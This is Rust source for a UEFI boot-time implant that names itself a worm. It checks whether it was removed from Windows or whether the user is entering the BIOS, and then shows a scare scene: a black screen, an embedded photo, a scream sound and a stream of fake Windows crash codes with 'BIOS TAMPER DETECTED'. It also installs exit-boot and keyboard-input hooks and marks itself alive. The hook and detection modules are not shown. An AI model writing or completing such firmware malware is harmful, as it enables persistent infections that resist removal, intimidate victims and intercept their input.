#![no_std]
#![no_main]
#![allow(dead_code)]

use core::ffi::c_void;
use core::fmt::Write;
use core::panic::PanicInfo;

use uefi::prelude::*;
use uefi::proto::console::gop::{GraphicsOutput, PixelFormat};
use uefi::proto::console::text::{Input, Key, KeySpecial};
use uefi::table::boot::{EventType, TimerDelay, Tpl};
use uefi::{guid, Guid};

mod audio;
mod detect;
mod hook;
mod image;

const WORM_GUID: Guid = guid!("8f0f1b7a-4c2d-4e9a-9a3b-1a2b3c4d5e6f");

#[entry]
fn main(image_handle: Handle, mut system_table: SystemTable<Boot>) -> Status {
    let _ = image_handle;

    let erased = detect::is_erased_from_windows(&system_table);
    let bios_attempt = detect::bios_entry_pressed(&system_table);

    if erased || bios_attempt {
        show_panic_scene(&mut system_table);
    }

    hook::install_exit_boot_hook(&system_table);
    hook::install_input_hook(&system_table);
    detect::mark_alive(&system_table);

    Status::SUCCESS
}

fn show_panic_scene(st: &mut SystemTable<Boot>) {
    // 1. Рисуем фото
    let photo: &[u8] = include_bytes!("../assets/photo.bmp");
    {
        let bs = st.boot_services();
        let gop_res = unsafe { bs.locate_protocol::<GraphicsOutput>() };
        if let Ok(mut scoped) = gop_res {
            let gop = scoped.get_mut();
            let mode = gop.current_mode_info();
            let (sw, sh) = mode.resolution();
            let stride = mode.stride();
            let fmt = mode.pixel_format();

            // чёрный фон
            {
                let mut fb = gop.frame_buffer();
                let len = fb.len();
                let p = fb.as_mut_ptr();
                unsafe {
                    for i in 0..len {
                        *p.add(i) = 0;
                    }
                }
            }

            // фото
            if fmt == PixelFormat::Rgb || fmt == PixelFormat::Bgr {
                let mut fb = gop.frame_buffer();
                let p = fb.as_mut_ptr();
                let len = fb.len();
                image::draw_bmp(photo, p, len, stride, sw, sh);
            }
        }
    }

    // 2. Звук
    let wav: &[u8] = include_bytes!("../assets/scream.wav");
    audio::play_wav(st.boot_services(), wav);

    // 3. «Много ошибок»
    // Берём bs до out, чтобы не было двойного borrow.
    let bs_ptr: *const uefi::table::boot::BootServices = st.boot_services();
    {
        let mut out = st.stdout();
        let _ = out.clear();
        let msgs = [
            "CRITICAL_PROCESS_DIED",
            "HAL_INITIALIZATION_FAILED",
            "KERNEL_SECURITY_CHECK_FAILURE",
            "IRQL_NOT_LESS_OR_EQUAL",
            "PAGE_FAULT_IN_NONPAGED_AREA",
            "SYSTEM_SERVICE_EXCEPTION",
            "UNEXPECTED_KERNEL_MODE_TRAP",
            "BUGCODE_NDIS_DRIVER",
            "WORM_IMPLANT_ALIVE",
            "BIOS TAMPER DETECTED",
        ];
        for line in msgs.iter() {
            let _ = out.write_str(line);
            let _ = out.write_str("\r\n");
            // stall через сырой указатель, чтобы не пересекать borrow с out
            unsafe {
                (*bs_ptr).stall(80_000);
            }
        }
    }
}

#[panic_handler]
fn panic(_info: &PanicInfo) -> ! {
    loop {}
}
